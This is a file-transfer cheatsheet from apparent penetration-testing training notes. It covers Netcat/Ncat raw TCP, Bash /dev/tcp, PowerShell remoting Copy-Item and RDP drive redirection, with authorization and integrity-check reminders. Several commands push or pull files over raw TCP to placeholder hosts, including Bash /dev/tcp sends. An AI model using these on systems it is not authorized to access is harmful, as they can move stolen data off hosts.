---
module: File Transfers
category: cheatsheet
os: [linux, windows]
tags:
  - cpts
  - file-transfer
  - netcat
  - ncat
  - bash
  - powershell-remoting
  - winrm
  - rdp
---

# Miscellaneous File Transfers — Cheatsheet

This section covers three alternative file-transfer approaches: raw TCP transfer with Netcat/Ncat or Bash `/dev/tcp`, PowerShell Remoting/WinRM session copying, and RDP drive redirection. Use them only in authorized labs, systems you administer, or explicitly approved security assessments.

See also [[Basic File Transfer Detection Evasion]] for User-Agent changes and LOLBIN/GTFOBins-based transfer techniques.

## Core concepts

### Direction matters

A transfer has two sides:

|Role|What it does|
|---|---|
|**Sender**|Reads a local file and writes its bytes to a connection|
|**Receiver**|Reads bytes from a connection and writes them into a local file|
|**Listener**|Binds a local TCP port and waits for a connection|
|**Connector**|Initiates the outbound TCP connection to the listener|

Data flow is usually:

```text
sender file → sender stdin → TCP connection → receiver stdout → receiver file
```

In shell syntax:

```bash
command < source-file     # Feed file to command through stdin
command > destination-file # Save command stdout to a file
```

Important: `>` creates the destination if absent and **overwrites/truncates** it if it already exists.

### Listener placement

Either side may listen:

|Design|Listener|Why use it|
|---|---|---|
|Push to target|Target listens; operator connects and sends|Works when the operator can reach an inbound target port|
|Pull from operator|Operator listens; target connects and receives|Useful when inbound connectivity to the target is blocked but the target can make outbound connections|

The second pattern often fits environments where the target is allowed to initiate outbound TCP connections but cannot accept unsolicited inbound connections.

## Netcat and Ncat

### Tool distinction

| Tool                   | Notes                                                                                                                                 |
| ---------------------- | ------------------------------------------------------------------------------------------------------------------------------------- |
| Original Netcat (`nc`) | Older, widely encountered implementation; flags and behavior vary by OS/package                                                       |
| Ncat (`ncat`)          | Nmap Project’s maintained implementation; supports SSL/TLS, IPv6, proxies, connection brokering, and explicit send/receive-only modes |

Always verify local syntax with:

```bash
nc -h
ncat --help
```

Different Netcat variants may use incompatible listener flags.

### Send file to a listening receiver

**Receiver** listens and redirects incoming bytes to a file:

```bash
# Original Netcat-style receiver
nc -l -p 8000 > received-file

# Ncat receiver: exit after incoming data is complete
ncat -l -p 8000 --recv-only > received-file
```

**Sender** connects to the receiver and feeds the local file into Netcat/Ncat:

```bash
# Original Netcat-style sender
nc -q 0 RECEIVER_IP 8000 < source-file

# Ncat sender: exit once its stdin/file reaches EOF
ncat --send-only RECEIVER_IP 8000 < source-file
```

### Pull file from a listening sender

This reverses the connection direction.

**Sender** listens and feeds its local file into the connection:

```bash
# Original Netcat-style sender
nc -l -p 443 -q 0 < source-file

# Ncat sender
ncat -l -p 443 --send-only < source-file
```

**Receiver** connects and saves all received bytes:

```bash
# Original Netcat-style receiver
nc SENDER_IP 443 > received-file

# Ncat receiver
ncat SENDER_IP 443 --recv-only > received-file
```

### Why the close flags matter

Raw TCP is a byte stream. Without an application protocol, the receiving side usually recognizes “transfer complete” when the sender closes its write side or terminates the connection.

|Option|Typical purpose|
|---|---|
|`nc -q 0`|Ask compatible original-Netcat variants to quit immediately after stdin reaches EOF|
|`ncat --send-only`|Ncat exits after its input has been exhausted; it does not wait for response bytes|
|`ncat --recv-only`|Ncat only receives and finishes after the connection closes|

If connection shutdown is not handled correctly, either side can remain open waiting for more data.

### Raw-TCP caveats

- No authentication, integrity checking, encryption, or resume support is inherent.
- The listener receives whatever connects first; bind/restrict it carefully in legitimate operations.
- File names are local choices; raw TCP sends bytes, not file metadata.
- A successful TCP connection does not prove the received file is complete or trustworthy.
- Verify the file after transfer with a known-good hash, file size, and appropriate signature checks.

Example integrity check:

```bash
sha256sum source-file
sha256sum received-file
```

The two hashes should match exactly.

## Bash `/dev/tcp`

### What it is

In compatible **Bash** builds, `/dev/tcp/HOST/PORT` is a Bash redirection feature, not an actual device in the Linux `/dev` filesystem. When Bash processes it as a redirection target, it opens an outbound TCP socket to the specified host and port.

General form:

```bash
/dev/tcp/HOST/PORT
```

It is Bash-specific; do not assume it works with POSIX `/bin/sh`, `dash`, BusyBox `sh`, or every shell.

### Receive a raw file

If a sender is already listening and immediately sends file bytes:

```bash
cat < /dev/tcp/SENDER_IP/PORT > received-file
```

Breakdown:

```bash
cat
  stdin  ← TCP connection opened by Bash to SENDER_IP:PORT
  stdout → received-file
```

Conceptual data path:

```text
Remote TCP sender → Bash socket → cat stdin → cat stdout → local file
```

The command ends when the remote peer closes the TCP stream or an error occurs.

### Send a raw file

To connect to a receiver and write local bytes:

```bash
cat source-file > /dev/tcp/RECEIVER_IP/PORT
```

This makes Bash create an outbound TCP connection and directs `cat`’s stdout—the source file’s bytes—to that socket.

### Limitations

- `/dev/tcp` performs only TCP connection/I/O; it does not implement HTTP, TLS, certificate validation, authentication, or a file-transfer protocol.
- A connection to port 443 is **not automatically HTTPS**. Bash does not negotiate TLS.
- `cat` can block until the peer closes the connection.
- Failed connections may leave an empty or partial destination file because `>` opens/truncates the file before or during command setup.
- Use timeouts in scripts where appropriate:

```bash
timeout 15 bash -c 'cat < /dev/tcp/SENDER_IP/PORT > received-file'
```

## PowerShell Remoting file copy

### When it helps

PowerShell Remoting can transfer files over an existing authenticated remote-management session when conventional HTTP/HTTPS/SMB file-sharing paths are unavailable or unsuitable.

On Windows, classic PowerShell remoting normally uses WinRM/WS-Management:

|Transport|Default port|Notes|
|---|---|---|
|WinRM over HTTP|TCP 5985|Common in domain-managed internal networks|
|WinRM over HTTPS|TCP 5986|Requires a configured certificate-backed listener|
|PowerShell over SSH|TCP 22 by default|Separate remoting transport, especially useful cross-platform|

A target must be configured to receive remoting connections, reachable through relevant firewalls, and the caller must have authorization for the selected PowerShell session endpoint.

### Authorization requirements

A caller normally needs one of the following:

- Local administrator privileges on the remote machine.
- Membership in the remote machine’s **Remote Management Users** group.
- Explicit access granted by the PowerShell session configuration / endpoint ACL.
- A delegated model such as Just Enough Administration (JEA), where configured.

Authentication and authorization are separate: valid credentials do not automatically mean the user can establish or use a remoting endpoint.

### Test WinRM connectivity

From an authorized source system:

```powershell
Test-NetConnection -ComputerName TARGET_HOST -Port 5985
```

A successful result such as:

```powershell
TcpTestSucceeded : True
```

means a TCP connection to that port succeeded. It does **not** by itself prove that credentials, WinRM authentication, or endpoint authorization will succeed.

For a protocol-aware test:

```powershell
Test-WSMan -ComputerName TARGET_HOST
```

### Create a persistent session

```powershell
$Session = New-PSSession -ComputerName TARGET_HOST
```

In a domain/Kerberos environment, use the target’s hostname or FQDN rather than an IP address when possible:

```powershell
$Session = New-PSSession -ComputerName target.example.local
```

A persistent session retains remote-side state until removed or disconnected.

### Copy local → remote

```powershell
Copy-Item `
  -Path 'C:\local\source-file' `
  -ToSession $Session `
  -Destination 'C:\remote\destination\'
```

Example:

```powershell
Copy-Item `
  -Path 'C:\samplefile.txt' `
  -ToSession $Session `
  -Destination 'C:\Users\Administrator\Desktop\'
```

### Copy remote → local

```powershell
Copy-Item `
  -Path 'C:\remote\source-file' `
  -FromSession $Session `
  -Destination 'C:\local\destination\'
```

Example:

```powershell
Copy-Item `
  -Path 'C:\Users\Administrator\Desktop\DATABASE.txt' `
  -FromSession $Session `
  -Destination 'C:\'
```

### Close the session

```powershell
Remove-PSSession $Session
```

### Remoting notes

- The remote command/session runs under the authenticated account’s context, subject to endpoint policy.
- Kerberos is normally preferred in Active Directory environments because it supports mutual authentication and avoids sending the user’s password to the target.
- Connecting by IP often prevents normal Kerberos SPN matching and may cause fallback/authentication problems.
- The second-hop problem can arise when a command running on the remote computer needs access to a third computer or file share.
- Avoid broad `TrustedHosts` changes and unnecessary CredSSP enablement; both can weaken the security model.

## RDP file transfer

### Clipboard copy/paste

When clipboard redirection is permitted, a file may be copied on the local machine and pasted into the RDP desktop session, or copied in the remote session and pasted locally.

This is convenient but depends on:

- RDP clipboard redirection being enabled.
- Group Policy/security controls not disabling clipboard sharing.
- Client and server behavior.
- Endpoint protection allowing the file to remain present.

### Drive/folder redirection

A more reliable method is exposing a local directory inside the remote Windows session as an RDP redirected drive.

From Linux with `rdesktop`:

```bash
rdesktop RDP_HOST \
  -d DOMAIN \
  -u USERNAME \
  -p 'PASSWORD' \
  -r disk:linux='/path/to/local/folder'
```

From Linux with `xfreerdp`:

```bash
xfreerdp /v:RDP_HOST \
  /d:DOMAIN \
  /u:USERNAME \
  /p:'PASSWORD' \
  /drive:linux,/path/to/local/folder
```

Inside the Windows RDP session, browse to:

```text
\\tsclient\
```

The redirected folder is normally available under the drive/resource name specified by the client, for example:

```text
\\tsclient\linux
```

Then use File Explorer, PowerShell, or command-line copy operations to transfer files between the remote computer and the redirected local folder.

### RDP notes

- RDP drive redirection requires permission; it may be disabled through RDP settings, policy, or security baselines.
- The redirected resource is tied to the RDP session and is generally not exposed as a normal system-wide share for other logged-on users.
- Security tooling may quarantine/delete suspicious content in either the local redirected folder or remote session.
- Do not treat RDP redirection as a stealth mechanism; endpoint, RDP, file-system, and clipboard activity may be logged.

## Selection guide

|Situation|Preferred option|Reason|
|---|---|---|
|Both hosts have Netcat/Ncat and a permitted TCP path|Ncat raw TCP|Simple and explicit one-way send/receive modes|
|Receiver lacks Netcat but has Bash|Bash `/dev/tcp`|Uses Bash network redirection to receive/send bytes|
|You already have authenticated Windows remoting access|`Copy-Item -ToSession/-FromSession`|Authenticated transfer over the existing remoting channel|
|You have authorized interactive RDP access|RDP drive redirection|Convenient GUI-based transfer with no separate raw listener|
|Need encryption, identity verification, resume, or robust error handling|A proper managed transfer protocol/tool|Raw Netcat and `/dev/tcp` do not supply these safeguards|

## Verification checklist

After an authorized transfer:

```text
[ ] Confirm file exists at the intended destination
[ ] Compare source and destination file size
[ ] Compare SHA-256 hashes
[ ] Confirm expected file type/signature
[ ] Check permissions/ownership where relevant
[ ] Remove temporary listeners and close remoting sessions
[ ] Record source, destination, operator, and approval as required
```

Linux hash verification:

```bash
sha256sum source-file received-file
```

PowerShell hash verification:

```powershell
Get-FileHash 'C:\path\to\file' -Algorithm SHA256
```

## Cleanup

- Stop temporary Netcat/Ncat listeners after the transfer completes.
- Remove temporary files from staging directories on both systems when they are no longer needed.
- Close PowerShell remoting sessions to avoid leaving stale authenticated sessions open.
- Disconnect RDP sessions and remove any temporary redirected-folder copies created for transfer.

```bash
# Stop a foreground listener with Ctrl+C, or terminate a background process if needed
pkill -f "nc -l -p 8000"
```

```powershell
# Remove a temporary received file (example path)
Remove-Item 'C:\Users\Administrator\Desktop\samplefile.txt' -Force -ErrorAction SilentlyContinue

# Close all open PowerShell remoting sessions
Get-PSSession | Remove-PSSession
```

## Fast recall

```text
Netcat/Ncat:
  Listener receives:  nc/ncat -l ... > file
  Sender supplies:    nc/ncat HOST PORT < file

Bash:
  Receive from sender: cat < /dev/tcp/HOST/PORT > file
  Send to receiver:    cat file > /dev/tcp/HOST/PORT

PowerShell remoting:
  $s = New-PSSession -ComputerName HOST
  Copy local → remote: Copy-Item -Path LOCAL -ToSession $s -Destination REMOTE
  Copy remote → local: Copy-Item -Path REMOTE -FromSession $s -Destination LOCAL
  Remove-PSSession $s

RDP:
  Redirect local folder with /drive or -r disk
  Browse remotely to \\tsclient\<resource-name>
```

The key operational principle is to choose a method that fits the available, authorized connectivity and identity path—then validate the received file’s integrity rather than trusting a successful-looking transfer.